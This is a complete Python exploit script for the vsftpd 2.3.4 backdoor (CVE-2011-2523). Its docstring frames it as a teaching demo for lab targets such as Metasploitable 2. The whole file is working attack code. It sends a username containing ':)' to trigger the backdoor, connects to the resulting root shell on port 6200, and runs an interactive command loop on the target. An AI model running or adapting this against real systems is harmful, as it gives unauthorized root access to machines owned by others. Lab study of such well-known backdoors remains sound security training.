#!/usr/bin/python3
"""
vsftpd 2.3.4 backdoor exploit (CVE-2011-2523) — teaching/demo build.

For use ONLY against intentionally vulnerable lab targets such as
Metasploitable 2. A username containing ':)' trips the backdoor, which
binds a root shell on TCP/6200.
"""
import argparse
import select
import socket
import sys
import time

BACKDOOR_PORT = 6200
TRIGGER_USER = b"smile:)\r\n"   # the ':)' smiley is what trips the backdoor
TRIGGER_PASS = b"whatever\r\n"  # password is irrelevant; anything works


def recv_until_idle(sock, idle=1.0, hard_cap=15.0):
    """Read from a socket until it stays quiet for `idle` seconds.

    More reliable than a fixed sleep + single recv: it drains bursty output
    and stops on its own when the remote stops talking. `hard_cap` bounds
    total wait so a long-running remote command can't hang the loop forever.
    """
    sock.setblocking(False)
    data = b""
    deadline = time.time() + hard_cap
    idle_until = time.time() + idle
    while time.time() < deadline and time.time() < idle_until:
        ready, _, _ = select.select([sock], [], [], 0.2)
        if ready:
            try:
                chunk = sock.recv(4096)
            except BlockingIOError:
                continue
            if not chunk:           # peer closed the connection
                break
            data += chunk
            idle_until = time.time() + idle   # reset idle timer on new data
    return data


def verify_target(ip, port, timeout=5.0):
    """Grab the FTP banner and sanity-check that it's vsftpd 2.3.4."""
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            banner = s.recv(1024).decode(errors="ignore").strip()
    except OSError as e:
        print(f"[-] Could not reach FTP on {ip}:{port}: {e}")
        return False
    print(f"[*] Banner: {banner}")
    if "2.3.4" not in banner:
        print("[!] Banner doesn't mention vsftpd 2.3.4 — target may not be vulnerable.")
    return True


def trigger_backdoor(ip, port, timeout=5.0):
    """Send a username containing ':)' to spawn the root shell on 6200."""
    print(f"[+] Triggering backdoor via FTP on {ip}:{port} ...")
    try:
        with socket.create_connection((ip, port), timeout=timeout) as s:
            s.recv(1024)                       # consume banner
            s.sendall(b"USER " + TRIGGER_USER)
            s.recv(1024)
            s.sendall(b"PASS " + TRIGGER_PASS)
            time.sleep(0.5)                    # let the trigger register
    except OSError as e:
        print(f"[-] Trigger failed: {e}")
        return False
    print("[+] Trigger sent.")
    return True


def open_shell(ip, shell_port, attempts=4, delay=0.5, timeout=5.0):
    """Connect to the spawned shell, retrying while the listener binds."""
    for i in range(1, attempts + 1):
        try:
            sock = socket.create_connection((ip, shell_port), timeout=timeout)
            print(f"[+] Shell open on {ip}:{shell_port}")
            return sock
        except OSError:
            print(f"[*] Shell not up yet (attempt {i}/{attempts}) ...")
            time.sleep(delay)
    return None


def interact(sock):
    """Simple interactive loop over the raw (no-PTY) backdoor shell."""
    # Confirm what we landed as — handy for the demo.
    sock.sendall(b"id; uname -a\n")
    print(recv_until_idle(sock).decode(errors="ignore"), end="")

    try:
        while True:
            cmd = input("vsftpd# ").strip()
            if cmd.lower() in ("exit", "quit"):
                break
            if not cmd:
                continue
            sock.sendall(cmd.encode() + b"\n")
            out = recv_until_idle(sock).decode(errors="ignore")
            print(out, end="" if out.endswith("\n") else "\n")
    except (KeyboardInterrupt, EOFError):
        print("\n[*] Exiting.")
    finally:
        # Tell the remote shell to exit, then tear down cleanly so the
        # backdoor process dies and frees port 6200 for the next run --
        # don't rely solely on EOF semantics.
        try:
            sock.setblocking(True)
            sock.sendall(b"exit\n")
            sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass            # socket may already be dead; that's fine
        sock.close()


def main():
    parser = argparse.ArgumentParser(
        description="vsftpd 2.3.4 backdoor interactive exploit (Metasploitable demo)")
    parser.add_argument("target", help="IP of the vulnerable host")
    parser.add_argument("-p", "--port", type=int, default=21,
                        help="FTP port (default 21)")
    parser.add_argument("-s", "--shell-port", type=int, default=BACKDOOR_PORT,
                        help=f"backdoor shell port (default {BACKDOOR_PORT})")
    parser.add_argument("--skip-verify", action="store_true",
                        help="skip the FTP banner check")
    args = parser.parse_args()

    if not args.skip_verify and not verify_target(args.target, args.port):
        sys.exit(1)
    if not trigger_backdoor(args.target, args.port):
        sys.exit(1)

    sock = open_shell(args.target, args.shell_port)
    if sock is None:
        print("[-] Could not reach the backdoor shell. It may already be bound "
              "from a prior run, or the target isn't vulnerable.")
        sys.exit(1)
    interact(sock)


if __name__ == "__main__":
    main()
